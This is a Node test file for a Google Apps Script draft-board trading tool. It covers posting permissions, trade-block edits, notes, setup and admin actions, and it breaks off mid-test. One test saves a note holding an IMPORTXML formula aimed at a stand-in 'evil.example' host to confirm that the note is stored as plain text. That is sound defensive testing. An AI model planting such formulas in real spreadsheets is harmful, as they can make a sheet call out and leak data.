// Tests for Code.gs (the Apps Script side) run against a small fake of Google Sheets, the cache,
// locks and script properties. node --test test/
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';

const SRC = readFileSync(new URL('../Code.gs', import.meta.url), 'utf8');

// ---- fakes ---------------------------------------------------------------------------
const colNum = (s) => s.split('').reduce((n, ch) => n * 26 + ch.charCodeAt(0) - 64, 0);
class FakeRange {
  constructor(sh, r, c, nr, nc) { Object.assign(this, { sh, r, c, nr, nc }); }
  _rows() { const o = []; for (let i = 0; i < this.nr; i++) { const row = []; for (let j = 0; j < this.nc; j++) row.push(this.sh._get(this.r + i, this.c + j)); o.push(row); } return o; }
  getValues() { return this._rows().map((x) => x.map((v) => (v === undefined ? '' : v))); }
  getDisplayValues() { return this._rows().map((x) => x.map((v) => (v === undefined || v === null ? '' : String(v)))); }
  getDisplayValue() { return this.getDisplayValues()[0][0]; }
  setValues(vals) { vals.forEach((row, i) => row.forEach((v, j) => this.sh._set(this.r + i, this.c + j, v))); return this; }
  setValue(v) { this.sh._set(this.r, this.c, v); return this; }
  clearContent() { for (let i = 0; i < this.nr; i++) for (let j = 0; j < this.nc; j++) this.sh._set(this.r + i, this.c + j, undefined); return this; }
  setNumberFormat(f) { this.sh.log.push(['fmt', this.r, this.c, this.nc, f]); return this; }
  getRow() { return this.r; }
  getColumn() { return this.c; }
  getNumColumns() { return this.nc; }
  getNumRows() { return this.nr; }
}
class FakeSheet {
  constructor(name, rows = [], maxRows = 0, maxCols = 0) {
    this.name = name; this.cells = rows.map((r) => r.slice());
    this.maxRows = Math.max(maxRows, rows.length); this.maxCols = Math.max(maxCols, ...rows.map((r) => r.length), 1);
    this.writes = 0; this.log = [];
  }
  getName() { return this.name; }
  _get(r, c) { const row = this.cells[r - 1]; return row ? row[c - 1] : undefined; }
  _set(r, c, v) {
    if (r > this.maxRows || c > this.maxCols) throw new Error('The coordinates of the range are outside the dimensions of the sheet.');
    while (this.cells.length < r) this.cells.push([]);
    this.cells[r - 1][c - 1] = v; this.writes++; this.log.push(['set', r, c]);
  }
  getRange(a, b, c, d) {
    if (typeof a === 'string') {
      const m = /^([A-Z]+)(\d+)(?::([A-Z]+)(\d+))?$/.exec(a);
      const c1 = colNum(m[1]), r1 = +m[2], c2 = m[3] ? colNum(m[3]) : c1, r2 = m[4] ? +m[4] : r1;
      return new FakeRange(this, r1, c1, r2 - r1 + 1, c2 - c1 + 1);
    }
    const r = a, col = b, nr = c || 1, nc = d || 1;
    if (r + nr - 1 > this.maxRows || col + nc - 1 > this.maxCols) throw new Error('The coordinates of the range are outside the dimensions of the sheet.');
    return new FakeRange(this, r, col, nr, nc);
  }
  getLastRow() { let last = 0; this.cells.forEach((row, i) => { if (row.some((v) => v !== undefined && v !== '')) last = i + 1; }); return last; }
  getMaxRows() { return this.maxRows; }
  getMaxColumns() { return this.maxCols; }
  insertRowsAfter(n, k) { this.maxRows += k; }
  insertColumnsAfter(n, k) { this.maxCols += k; }
  setFrozenRows() {} setColumnWidth() {}
  hideSheet() { this.hidden = true; }
}
class FakeBook {
  constructor(name, sheets) { this.name = name; this.sheets = sheets; }
  getName() { return this.name; }
  getSheetByName(n) { return this.sheets.find((s) => s.name === n) || null; }
  insertSheet(n) { const s = new FakeSheet(n, [], 1000, 26); this.sheets.push(s); return s; }
  getSheets() { return this.sheets.slice(); }
  deleteSheet(s) { this.sheets = this.sheets.filter((x) => x !== s); }
}

// The Draft Board world: 2 tiers, 3 GMs. Rival: 2 teams x 3 rounds (picks 1-6); Master: 1 round (picks 1-2)
function world(over = {}) {
  const AGM = '400098106307248129';
  const pick = (t, rd, n, pr, o, w, f, k = '') => [t, String(rd), String(n), String(pr), o, w, f, k];
  const picks = [['Tier', 'Round', 'Pick #', 'Pick in round', 'Origin', 'Owner', 'Franchise', 'Keeper']].concat([
    pick('Rival', 1, 1, 1, 'Alpha', 'Alpha', 'Art Club'), pick('Rival', 1, 2, 2, 'ArcFives', 'ArcFives', "The King's Court"),
    pick('Rival', 2, 3, 1, 'Alpha', 'Alpha', 'Art Club'), pick('Rival', 2, 4, 2, 'ArcFives', 'Alpha', 'Art Club'),
    pick('Rival', 3, 5, 1, 'Alpha', 'Alpha', 'Art Club', 'Some Keeper'), pick('Rival', 3, 6, 2, 'ArcFives', 'ArcFives', "The King's Court"),
    pick('Master', 1, 1, 1, 'Bravo', 'Bravo', 'Buggin Out'), pick('Master', 1, 2, 2, 'Alpha', 'Alpha', 'Art Club')
  ]);
  const tiers = [['Tier', 'Teams', 'Rounds', '# Picks', 'Rank'], ['Master', '2', '1', '2', '1'], ['Rival', '2', '3', '6', '2']];
  const gmRow = (n, tier, gm, fr) => { const r = new Array(15).fill(''); r[0] = String(n); r[1] = tier; r[2] = gm; r[14] = fr; return r; };
  const totals = [['#', "GM's Tier", 'GM'].concat(new Array(12).fill('x')),
    gmRow(1, 'Rival', 'Alpha', 'Art Club'), gmRow(2, 'Master', 'Bravo', 'Buggin Out'), gmRow(3, 'Rival', 'ArcFives', "The King's Court")];
  const mms = [['RSC ID', 'Player Name', 'Discord ID', 'Active'],
    ['RSC1', 'Old Alpha Name', '111', 'TRUE'], ['RSC2', 'Bravo', '222', 'TRUE'], ['RSC3', 'Archon Dragon', '333', 'TRUE'], ['RSC4', 'Some Staff', '444', 'FALSE']];
  const contracts = [['RSC ID', 'Player Name', 'Franchise'], ['RSC1', 'Alpha', 'Art Club'], ['RSC2', 'Bravo', 'Buggin Out'], ['RSC3', 'Archon Dragon', "The King's Court"]];
  const franchises = [['Franchise', 'GM', 'Prefix'], ['Art Club', 'Alpha', 'ART'], ['Buggin Out', 'Bravo', 'BUG'], ["The King's Court", 'Archon Dragon', 'TKC']];
  const tradeBlock = new FakeSheet('Trade Block', [['Trade Block postings'], ['Type: ...'], ['GM', 'Type', 'Tier', 'Round', 'Pick #', 'To round', 'To pick']], 305, 7);
  const contractsBook = new FakeBook('S27 RSC 3s Contracts', [new FakeSheet('MMS', mms), new FakeSheet('Contracts', contracts), new FakeSheet('Franchises', franchises)]);
  const book = new FakeBook('RSC Draft Board Analyzer', [
    tradeBlock,
    new FakeSheet('Import', [['Draft layout', 'https://drive.example/draft'], ['Contracts', 'https://contracts.example/book'], ['Season', '']]),
    new FakeSheet('Picks Data', picks, 3000, 26), new FakeSheet('Tier Settings', tiers, 31, 7), new FakeSheet('Totals Calc', totals, 1000, 26)
  ]);
  const props = { SHEET_ID: 'DBA', GAS_SECRET: 'gas-key', ADMIN_PIN: '4321' };
  const external = { 'https://drive.example/draft': new FakeBook('S28 Draft Layout', []), 'https://contracts.example/book': contractsBook };
  if (over.noContractsLink) book.getSheetByName('Import').cells[1][1] = '';
  const store = new Map();
  const cache = {
    get: (k) => (store.has(k) ? store.get(k) : null),
    put: (k, v) => { store.set(k, v); }, putAll: (o) => { Object.entries(o).forEach(([k, v]) => store.set(k, v)); },
    getAll: (keys) => { const o = {}; keys.forEach((k) => { if (store.has(k)) o[k] = store.get(k); }); return o; },
    remove: (k) => { store.delete(k); }
  };
  const hooks = {};
  const ctx = vm.createContext({
    console, Date, JSON, Math, Number, String, Array, Object, Error,
    Logger: { lines: [], log(f, ...a) { this.lines.push(String(f).replace(/%s/g, () => a.shift())); } },
    SpreadsheetApp: { openById: (id) => { if (id === 'DBA') return book; if (external[id]) return external[id]; throw new Error('No access to ' + id); },
      openByUrl: (u) => { if (external[u]) return external[u]; throw new Error('No access to ' + u); }, flush() {} },
    CacheService: { getScriptCache: () => cache },
    LockService: { getScriptLock: () => ({ tryLock: () => true, releaseLock() {} }) },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => (k in props ? props[k] : null), setProperty: (k, v) => { props[k] = String(v); }, deleteProperty: (k) => { delete props[k]; } }) },
    Utilities: { getUuid: () => Math.random().toString(16).slice(2) + '00000000', sleep: () => { if (hooks.sleep) hooks.sleep(); } },
    ContentService: { MimeType: { JSON: 'json' }, createTextOutput: (t) => ({ text: t, setMimeType() { return this; } }) }
  });
  vm.runInContext(SRC + '\n;globalThis.api = {resolveWho_, savePost_, getData, doPost, setupTabs, testRead, checkSetup_, build_, pruneBoard_, maybePrune_, previewPrune, warmCache, warmNow_, doGet, readCache_, writeCache_};', ctx);
  return { external, api: ctx.api, book, tradeBlock, contractsBook, props, AGM, ctx, cache, store, hooks, Logger: ctx.Logger };
}
const rows = (w) => w.tradeBlock.cells.slice(3).filter((r) => r.some((v) => v !== undefined && v !== ''));
const saved = (json) => { const o = JSON.parse(json); assert.ok(!o.postError, o.postError); return o; };

// ---- who may post ----------------------------------------------------------------------
test('GM: Discord ID -> RSC ID -> name -> franchise -> the Draft Board GM (Contracts name wins over MMS name)', () => {
  const w = world();
  const who = w.api.resolveWho_('111', []);
  assert.deepEqual(JSON.parse(JSON.stringify(who)), { canPost: true, gm: 'Alpha', franchise: 'Art Club', how: 'gm', why: '', admin: false });
});

test('GM whose name differs between the contracts sheet and the Draft Board is linked by franchise', () => {
  const who = world().api.resolveWho_('333', []);
  assert.equal(who.canPost, true);
  assert.equal(who.gm, 'ArcFives');            // Draft Board name; the contracts sheet says "Archon Dragon"
  assert.equal(who.franchise, "The King's Court");
});

test('AGM: Assistant GM role plus one franchise role -> that franchise\'s GM', () => {
  const w = world();
  vm.runInContext('setupTabs()', w.ctx);
  const sh = w.book.getSheetByName('Franchise Roles');
  sh.cells[1] = ['Art Club', 'ROLE_ART']; sh.cells[2] = ['Buggin Out', 'ROLE_BUG'];   // test ids in place of the seeded ones
  const who = w.api.resolveWho_('777', [w.AGM, 'ROLE_ART', 'something else']);
  assert.equal(who.canPost, true); assert.equal(who.how, 'agm'); assert.equal(who.gm, 'Alpha');
});

test('AGM role without a franchise role, two franchise roles, or franchise role without the AGM role: cannot post', () => {
  const w = world();
  vm.runInContext('setupTabs()', w.ctx);
  const sh = w.book.getSheetByName('Franchise Roles');
  sh.cells[1] = ['Art Club', 'ROLE_ART']; sh.cells[2] = ['Buggin Out', 'ROLE_BUG'];
  const none = w.api.resolveWho_('777', [w.AGM]);
  assert.equal(none.canPost, false); assert.match(none.why, /no franchise role/);
  const two = w.api.resolveWho_('777', [w.AGM, 'ROLE_ART', 'ROLE_BUG']);
  assert.equal(two.canPost, false); assert.match(two.why, /more than one franchise role/);
  const transactions = w.api.resolveWho_('777', ['ROLE_ART']);   // a player on the franchise, not an AGM
  assert.equal(transactions.canPost, false); assert.match(transactions.why, /Only GMs and Assistant GMs/);
});

test('staff who are neither: view only; unknown Discord account: view only', () => {
  const w = world();
  assert.match(w.api.resolveWho_('444', []).why, /Only GMs and Assistant GMs can post/);   // in MMS, not a GM
  assert.match(w.api.resolveWho_('999', []).why, /Only GMs and Assistant GMs can post/);   // not in MMS
  assert.match(w.api.resolveWho_('', []).why, /Sign in again/);
});

test('contracts sheet not ready (link empty): GMs get a clear message, AGMs still work', () => {
  const w = world({ noContractsLink: true });
  vm.runInContext('setupTabs()', w.ctx);
  const sh = w.book.getSheetByName('Franchise Roles'); sh.cells[1] = ['Art Club', 'ROLE_ART'];
  const gm = w.api.resolveWho_('111', []);
  assert.equal(gm.canPost, false); assert.match(gm.why, /could not read the contracts sheet/);
  assert.equal(w.api.resolveWho_('777', [w.AGM, 'ROLE_ART']).canPost, true);
});

// ---- saves: who, add, del ----------------------------------------------------------------
const as = (id, extra = {}) => Object.assign({ discordId: id, roles: [], postedBy: 'tester' }, extra);

test('add: a GM adds for themselves, the row records who posted, the tab grows to 1000 rows + Posted by column', () => {
  const w = world();
  assert.equal(w.tradeBlock.getMaxColumns(), 7);
  saved(w.api.savePost_(as('111', { action: 'add', gm: 'Alpha', type: 'LTA', tier: 'Rival', round: 2, pick: 3 })));
  const r = rows(w);
  assert.deepEqual(r[0].slice(0, 8), ['Alpha', 'LTA', 'Rival', 2, 3, '', '', 'tester']);
  assert.ok(w.tradeBlock.getMaxColumns() >= 8 && w.tradeBlock.getMaxRows() >= 1003);
});

test('add / del / paste for another GM, or by someone who is not a GM or AGM, is refused', () => {
  const w = world();
  const e = JSON.parse(w.api.savePost_(as('111', { action: 'add', gm: 'Bravo', type: 'LTF', tier: 'Rival', round: 1 })));
  assert.match(e.postError, /only post for Alpha/);
  const s = JSON.parse(w.api.savePost_(as('444', { action: 'add', gm: 'Alpha', type: 'LTF', tier: 'Rival', round: 1 })));
  assert.match(s.postError, /Only GMs and Assistant GMs/);
  const p = JSON.parse(w.api.savePost_(as('111', { action: 'paste', gm: 'Bravo', entries: [{ type: 'LTF', tier: 'Rival', round: 1 }] })));
  assert.match(p.postError, /only post for Alpha/);
  assert.equal(rows(w).length, 0);
});

test('add checks ownership (LTA needs an owned, non-keeper pick), round count and direction', () => {
  const w = world();
  const bad = (o) => JSON.parse(w.api.savePost_(as('111', Object.assign({ action: 'add', gm: 'Alpha' }, o)))).postError;
  assert.match(bad({ type: 'LTA', tier: 'Rival', round: 1, pick: 2 }), /does not own/);          // pick 2 is ArcFives'
  assert.match(bad({ type: 'LTA', tier: 'Rival', round: 3 }), /does not own/);                   // Alpha's round 3 pick is a keeper
  assert.match(bad({ type: 'LTF', tier: 'Rival', round: 9 }), /has 3 rounds/);
  assert.match(bad({ type: 'LTU', tier: 'Rival', round: 2, pick: 3, toRound: 3 }), /same or an earlier round/);
  assert.match(bad({ type: 'LTD', tier: 'Rival', round: 2, pick: 3, toRound: 1 }), /same or a later round/);
  assert.match(bad({ type: 'LTF', tier: 'Nope', round: 1 }), /Unknown tier/);
  assert.match(bad({ type: 'LTA', tier: 'Rival', round: 2, toRound: 1 }), /Only LTU and LTD/);
});

test('del works even when the pick is no longer owned; clear is for the Admin role', () => {
  const w = world();
  saved(w.api.savePost_(as('111', { action: 'add', gm: 'Alpha', type: 'LTA', tier: 'Rival', round: 2, pick: 3 })));
  w.book.getSheetByName('Picks Data').cells[3][5] = 'Bravo';          // pick 3 traded away since
  w.store.clear();
  saved(w.api.savePost_(as('111', { action: 'del', gm: 'Alpha', type: 'LTA', tier: 'Rival', round: 2, pick: 3 })));
  assert.equal(rows(w).length, 0);
  saved(w.api.savePost_(as('222', { action: 'add', gm: 'Bravo', type: 'LTF', tier: 'Rival', round: 1 })));
  assert.match(JSON.parse(w.api.savePost_(as('111', { action: 'clear', gm: '' }))).postError, /Admins only/);     // a GM cannot
  assert.match(JSON.parse(w.api.savePost_({ action: 'clear', gm: '', pin: '4321' })).postError, /Admins only/);   // the old PIN no longer works
  assert.equal(rows(w).length, 1);
  saved(w.api.savePost_({ action: 'clear', gm: '', discordId: '444', roles: ['400096325678530580'] }));
  assert.equal(rows(w).length, 0);
});

// ---- paste -------------------------------------------------------------------------------
test('paste REPLACES the GM\'s own rows only, in one write, and records who posted', () => {
  const w = world();
  saved(w.api.savePost_(as('222', { action: 'add', gm: 'Bravo', type: 'LTF', tier: 'Rival', round: 1 })));
  saved(w.api.savePost_(as('111', { action: 'add', gm: 'Alpha', type: 'LTA', tier: 'Rival', round: 2, pick: 3 })));
  saved(w.api.savePost_(as('111', { action: 'add', gm: 'Alpha', type: 'LTF', tier: 'Rival', round: 1 })));
  const out = saved(w.api.savePost_(as('111', { action: 'paste', gm: 'Alpha', entries: [
    { type: 'LTD', tier: 'Rival', round: 2, pick: 4, toRound: 3, toPick: '' },
    { type: 'LTU', tier: 'Master', round: 1, pick: 2, toRound: '', toPick: '' },
    { type: 'LTU', tier: 'Master', round: 1, pick: 2, toRound: '', toPick: '' }          // duplicate in the paste
  ] })));
  const mine = rows(w).filter((r) => r[0] === 'Alpha'), theirs = rows(w).filter((r) => r[0] === 'Bravo');
  assert.equal(mine.length, 2);
  assert.deepEqual(mine.map((r) => r.slice(1, 7).join('|')).sort(), ['LTD|Rival|2|4|3|', 'LTU|Master|1|2||']);
  assert.ok(mine.every((r) => r[7] === 'tester'));
  assert.equal(theirs.length, 1);
  assert.equal(out.posts.filter((p) => p[0] === 'Alpha').length, 2);          // the returned data is fresh
});

test('paste with one wrong entry writes nothing at all', () => {
  const w = world();
  saved(w.api.savePost_(as('111', { action: 'add', gm: 'Alpha', type: 'LTA', tier: 'Rival', round: 2, pick: 3 })));
  const before = JSON.stringify(rows(w));
  const e = JSON.parse(w.api.savePost_(as('111', { action: 'paste', gm: 'Alpha', entries: [
    { type: 'LTF', tier: 'Rival', round: 1 }, { type: 'LTA', tier: 'Rival', round: 1, pick: 2 }] })));
  assert.match(e.postError, /Entry 2: .*does not own/);
  assert.equal(JSON.stringify(rows(w)), before);
});

test('paste with only lines for Notes adds to Notes and leaves the rows alone; nothing at all is an error', () => {
  const w = world();
  saved(w.api.savePost_(as('111', { action: 'add', gm: 'Alpha', type: 'LTF', tier: 'Rival', round: 1 })));
  const out = saved(w.api.savePost_(as('111', { action: 'paste', gm: 'Alpha', entries: [], notesAdd: 'Futures\nAnything Rival' })));
  assert.equal(rows(w).length, 1);
  assert.equal(out.notes.Alpha, 'Futures\nAnything Rival');
  const again = saved(w.api.savePost_(as('111', { action: 'paste', gm: 'Alpha', entries: [{ type: 'LTF', tier: 'Rival', round: 2 }], notesAdd: 'More' })));
  assert.equal(again.notes.Alpha, 'Futures\nAnything Rival\nMore');
  assert.match(JSON.parse(w.api.savePost_(as('111', { action: 'paste', gm: 'Alpha', entries: [] }))).postError, /Nothing to post/);
});

test('paste: limits (200 entries per paste, 1000 rows on the board)', () => {
  const w = world();
  const many = Array.from({ length: 201 }, () => ({ type: 'LTF', tier: 'Rival', round: 1 }));
  assert.match(JSON.parse(w.api.savePost_(as('111', { action: 'paste', gm: 'Alpha', entries: many }))).postError, /Too many lines/);
  // fill the board with other GMs' rows, then paste one more for Alpha
  saved(w.api.savePost_(as('222', { action: 'add', gm: 'Bravo', type: 'LTF', tier: 'Rival', round: 1 })));
  const tb = w.tradeBlock;
  for (let i = 0; i < 999; i++) { tb.cells[3 + 1 + i] = ['Bravo', 'LTF', 'Rival', 1, i + 100, '', '', '']; }
  const e = JSON.parse(w.api.savePost_(as('111', { action: 'paste', gm: 'Alpha', entries: [{ type: 'LTF', tier: 'Rival', round: 1 }, { type: 'LTF', tier: 'Rival', round: 2 }] })));
  assert.match(e.postError, /Trade Board is full/);
});

// ---- notes -------------------------------------------------------------------------------
test('notes: a GM saves their own; others are refused; the Admin role allows any GM; 300 characters max', () => {
  const w = world();
  const out = saved(w.api.savePost_(as('111', { action: 'notes', gm: 'Alpha', text: '  Open to player trades.  ' })));
  assert.equal(out.notes.Alpha, 'Open to player trades.');
  assert.match(JSON.parse(w.api.savePost_(as('111', { action: 'notes', gm: 'Bravo', text: 'x' }))).postError, /only post for Alpha/);
  assert.match(JSON.parse(w.api.savePost_(as('444', { action: 'notes', gm: 'Bravo', text: 'x' }))).postError, /Only GMs/);
  assert.match(JSON.parse(w.api.savePost_({ action: 'notes', gm: 'Bravo', text: 'x', pin: '4321' })).postError, /Sign in again|Only GMs/);   // the old PIN no longer works
  assert.equal(saved(w.api.savePost_({ action: 'notes', gm: 'Bravo', text: 'Admin edit', discordId: '444', roles: ['400096325678530580'] })).notes.Bravo, 'Admin edit');
  assert.match(JSON.parse(w.api.savePost_(as('111', { action: 'notes', gm: 'Alpha', text: 'x'.repeat(301) }))).postError, /300 characters/);
  assert.equal(saved(w.api.savePost_(as('111', { action: 'notes', gm: 'Alpha', text: '' }))).notes.Alpha, undefined);   // empty clears
});

// ---- setup -------------------------------------------------------------------------------
test('setupTabs makes Franchise Roles (28 rows), Trade Notes and grows the Trade Board; running it again changes nothing', () => {
  const w = world();
  vm.runInContext('setupTabs()', w.ctx);
  const fr = w.book.getSheetByName('Franchise Roles');
  assert.equal(fr.getLastRow(), 29);
  const ids = fr.cells.slice(1).map((r) => r[1]);
  assert.equal(new Set(ids).size, 28);
  assert.ok(ids.every((i) => /^\d{17,19}$/.test(i)));
  assert.ok(!ids.includes(w.AGM));
  assert.ok(w.book.getSheetByName('Trade Notes'));
  assert.equal(w.tradeBlock.getMaxRows(), 1003);
  assert.equal(w.tradeBlock.cells[2][7], 'Posted by');
  const snapshot = JSON.stringify(fr.cells);
  vm.runInContext('setupTabs()', w.ctx);
  assert.equal(JSON.stringify(fr.cells), snapshot);
});

test('doPost: action "who" returns who; the Worker key is required', () => {
  const w = world();
  const out = (body, key = 'gas-key') => JSON.parse(w.api.doPost({ parameter: { key }, postData: { contents: JSON.stringify(body) } }).text);
  assert.equal(out({ action: 'who', discordId: '111', roles: [] }).who.gm, 'Alpha');
  assert.equal(out({ action: 'who', discordId: '111' }, 'nope').error, 'unauthorized');
});

test('getData still works with the old 7-column, 305-row Trade Block tab (reads never change the sheet)', () => {
  const w = world();
  const d = JSON.parse(w.api.getData(false));
  assert.equal(d.gms.length, 3);
  assert.deepEqual(d.posts, []);
  assert.deepEqual(d.notes, {});
  assert.equal(w.tradeBlock.getMaxRows(), 305);
});

test('testRead reports the setup (roles tab, contracts sheet) without throwing', () => {
  const w = world();
  vm.runInContext('setupTabs()', w.ctx);
  w.api.testRead();
  const log = w.ctx.Logger.lines.join('\n');
  assert.match(log, /Franchise Roles tab: 28 rows/);
  assert.match(log, /Contracts sheet: S27 RSC 3s Contracts \(MMS rows: 4\)/);
  assert.match(log, /Franchises on the Draft Board with no role row:/);
});

test('a note that starts with "=" is stored as text: the cells are formatted as plain text before the write', () => {
  const w = world();
  saved(w.api.savePost_(as('111', { action: 'notes', gm: 'Alpha', text: '=IMPORTXML("https://evil.example","//a")' })));
  const sh = w.book.getSheetByName('Trade Notes');
  const fmt = sh.log.findIndex((e) => e[0] === 'fmt' && e[4] === '@' && e[2] === 1 && e[3] >= 3);
  const set = sh.log.findIndex((e, i) => e[0] === 'set' && e[2] === 2 && i > fmt);
  assert.ok(fmt >= 0 && set > fmt, 'plain-text format must come before the value is written');
  assert.equal(JSON.parse(w.api.getData(false)).notes.Alpha.charAt(0), '=');
});

test('testRead warns about damaged Discord IDs on the MMS tab', () => {
  const w = world();
  w.contractsBook.getSheetByName('MMS').cells[1][2] = '1.0001E+17';
  vm.runInContext('setupTabs()', w.ctx);
  w.api.testRead();
  assert.match(w.ctx.Logger.lines.join('\n'), /Discord IDs that look right \(17-19 digits\): 0 of 4 .*damaged/);
});

test('AGM still works after a franchise rename if the GM is unchanged (backup GM name on the roles tab)', () => {
  const w = world();
  vm.runInContext('setupTabs()', w.ctx);
  const sh = w.book.getSheetByName('Franchise Roles');
  assert.equal(sh.cells[1][2], 'Alpha');                       // setupTabs filled the GM name
  sh.cells[1] = ['Art Club OLD NAME', 'ROLE_ART', 'Alpha']; w.store.clear();
  const who = w.api.resolveWho_('777', [w.AGM, 'ROLE_ART']);
  assert.equal(who.canPost, true); assert.equal(who.gm, 'Alpha'); assert.equal(who.franchise, 'Art Club');
  w.api.testRead();
  assert.match(w.ctx.Logger.lines.join(' | '), /still work through the backup GM name.*Art Club OLD NAME/);
  sh.cells[1] = ['Art Club OLD NAME', 'ROLE_ART', 'Someone Else']; w.store.clear();   // both changed: cannot tell
  assert.equal(w.api.resolveWho_('777', [w.AGM, 'ROLE_ART']).canPost, false);
});

// ---- Admin can manage any GM (demo period; test mode is gone) ----------------------------
const ADMIN = '400096325678530580';
const adm = (extra = {}) => Object.assign({ discordId: '444', roles: [ADMIN], postedBy: 'admin1' }, extra);

test('admin: resolveWho_ reports admin and may post for any GM (gm *); others are unchanged', () => {
  const w = world();
  const a = w.api.resolveWho_('444', [ADMIN]);
  assert.equal(a.admin, true); assert.equal(a.canPost, true); assert.equal(a.gm, '*');
  assert.equal(w.api.resolveWho_('111', []).admin, false);
  assert.equal(w.api.resolveWho_('111', []).gm, 'Alpha');
});

test('admin: add / del / paste for any GM; pick ownership is still checked; test mode is gone', () => {
  const w = world();
  saved(w.api.savePost_(adm({ action: 'add', gm: 'Bravo', type: 'LTF', tier: 'Rival', round: 1 })));
  assert.deepEqual(rows(w).map((x) => x[0] + x[3]), ['Bravo1']);
  assert.equal(rows(w)[0][7], 'admin1');                          // plain Posted by, no TEST tag
  saved(w.api.savePost_(adm({ action: 'paste', gm: 'Alpha', entries: [{ type: 'LTF', tier: 'Rival', round: 2 }] })));
  assert.deepEqual(rows(w).map((x) => x[0] + x[3]).sort(), ['Alpha2', 'Bravo1']);
  saved(w.api.savePost_(adm({ action: 'del', gm: 'Bravo', type: 'LTF', tier: 'Rival', round: 1 })));
  assert.deepEqual(rows(w).map((x) => x[0] + x[3]), ['Alpha2']);
  assert.match(JSON.parse(w.api.savePost_(adm({ action: 'add', gm: 'Bravo', type: 'LTF', tier: 'Rival', round: 7 }))).postError, /has \d+ rounds/);   // rounds 7-12 refused
  assert.match(JSON.parse(w.api.savePost_(adm({ action: 'add', gm: 'Bravo', type: 'LTA', tier: 'Rival', round: 1, pick: 99 }))).postError, /does not own/);
  assert.match(JSON.parse(w.api.savePost_(adm({ action: 'cleartest', gm: '' }))).postError, /Unknown action/);
  const e = JSON.parse(w.api.savePost_(as('111', { action: 'add', gm: 'Bravo', type: 'LTF', tier: 'Rival', round: 1 })));
  assert.match(e.postError, /only post for Alpha/);                // a non-admin still cannot
});

test('season sheets: an Admin sets Import!B1 / B2 from a link or ID; bad ids, no access and non-admins are refused', () => {
  const w = world();
  const ID1 = 'A'.repeat(30), ID2 = 'b-_c'.repeat(8);
  w.external[ID1] = new (w.book.constructor)('S29 Draft Layout', []);
  w.external[ID2] = new (w.book.constructor)('Contracts S29', []);
  const imp = w.book.getSheetByName('Import');
  const ask = (o, id = '444', roles = [ADMIN]) => JSON.parse(w.api.doPost({ parameter: { key: 'gas-key' }, postData: { contents: JSON.stringify(Object.assign({ discordId: id, roles, postedBy: 'admin1' }, o)) } }).text);
  const st = ask({ action: 'adminstate' });
  assert.equal(st.sheets.layout, 'https://drive.example/draft');
  const ok = ask({ action: 'sheetsset', layout: 'https://docs.google.com/spreadsheets/d/' + ID1 + '/edit#gid=0', contracts: ID2 });
  assert.ok(!ok.postError, ok.postError);
  assert.equal(imp.cells[0][1], 'https://docs.google.com/spreadsheets/d/' + ID1 + '/edit');
  assert.equal(imp.cells[1][1], 'https://docs.google.com/spreadsheets/d/' + ID2 + '/edit');
  assert.match(ok.sheetsMsg, /S29 Draft Layout/);
  assert.equal(ok.sheets.contracts, imp.cells[1][1]);
  ask({ action: 'sheetsset', layout: '' , contracts: '' });                                  // nothing entered: refused, cells kept
  assert.match(ask({ action: 'sheetsset', layout: '', contracts: '' }).postError, /at least one/);
  assert.match(ask({ action: 'sheetsset', layout: 'not a sheet' }).postError, /not a Google Sheets/);
  assert.match(ask({ action: 'sheetsset', layout: 'C'.repeat(30) }).postError, /Cannot open/);
  assert.equal(imp.cells[0][1], 'https://docs.google.com/spreadsheets/d/' + ID1 + '/edit');  // unchanged by the failures
  assert.match(ask({ action: 'sheetsset', layout: ID1 }, '111', []).postError, /Admins only/);
});

test('a save updates the cached data in place (no full rebuild): fresh posts and notes, same builtAt', () => {
  const w = world();
  const first = JSON.parse(w.api.getData(false));
  const out = saved(w.api.savePost_(as('111', { action: 'add', gm: 'Alpha', type: 'LTF', tier: 'Rival', round: 1 })));
  assert.equal(out.builtAt, first.builtAt);                      // not rebuilt
  assert.equal(out.posts.length, 1);
  const n = saved(w.api.savePost_(as('111', { action: 'notes', gm: 'Alpha', text: 'hello' })));
  assert.equal(n.builtAt, first.builtAt);
  assert.equal(n.notes.Alpha, 'hello'); assert.equal(n.posts.length, 1);
  const again = JSON.parse(w.api.getData(false));                // a later read sees the same
  assert.equal(again.builtAt, first.builtAt); assert.equal(again.posts.length, 1); assert.equal(again.notes.Alpha, 'hello');
  assert.deepEqual(again.picks, first.picks);
});

test('Clear removes the Notes too: one GM, or everyone', () => {
  const w = world();
  saved(w.api.savePost_(as('111', { action: 'notes', gm: 'Alpha', text: 'a notes' })));
  saved(w.api.savePost_(as('222', { action: 'notes', gm: 'Bravo', text: 'b notes' })));
  saved(w.api.savePost_(as('222', { action: 'add', gm: 'Bravo', type: 'LTF', tier: 'Rival', round: 1 })));
  const one = saved(w.api.savePost_({ action: 'clear', gm: 'Alpha', discordId: '444', roles: ['400096325678530580'] }));
  assert.equal(one.notes.Alpha, undefined); assert.equal(one.notes.Bravo, 'b notes'); assert.equal(one.posts.length, 1);
  const all = saved(w.api.savePost_({ action: 'clear', gm: '', discordId: '444', roles: ['400096325678530580'] }));
  assert.deepEqual(all.notes, {}); assert.equal(all.posts.length, 0);
  assert.equal(w.book.getSheetByName('Trade Notes').cells[0][0], 'GM');   // header kept
});

// ---- player trades in Trade Check ----------------------------------------------------------
function withPlayers(w) {
  const row = (id, name, fr, team, status, tier) => [id, name, fr, team, '1500', '1500', status, '', '', tier];
  const sh = w.contractsBook.getSheetByName('Contracts');
  w.contractsBook.sheets[w.contractsBook.sheets.indexOf(sh)] = new FakeSheet('Contracts', [
    ['RSC ID', 'Player Name', 'Franchise', 'Team', 'Base', 'Eff', 'Status', '', '', 'Tier'],
    row('RSC1', 'Alpha', 'Art Club', 'Artists', 'GM (Unsigned)', 'Rival'),
    row('RSC7', '@MV | Cam', 'Art Club', 'Nighthawks', 'Rostered', 'Master'),
    row('RSC8', 'Free Guy', 'Art Club', 'Artists', 'Free Agent', 'Rival'),
    row('RSC9', 'Court Jester', "The King's Court", 'Jesters', 'Rostered', 'Rival'),
    row('RSC10', 'Lost Soul', 'Gone Franchise', 'Ghosts', 'Rostered', 'Rival')
  ]);
}

test('getData lists rostered players on a Draft Board GM franchise with team, tier and RSC ID (no Discord ids)', () => {
  const w = world(); withPlayers(w);
  const raw = w.api.getData(false);
  const d = JSON.parse(raw);
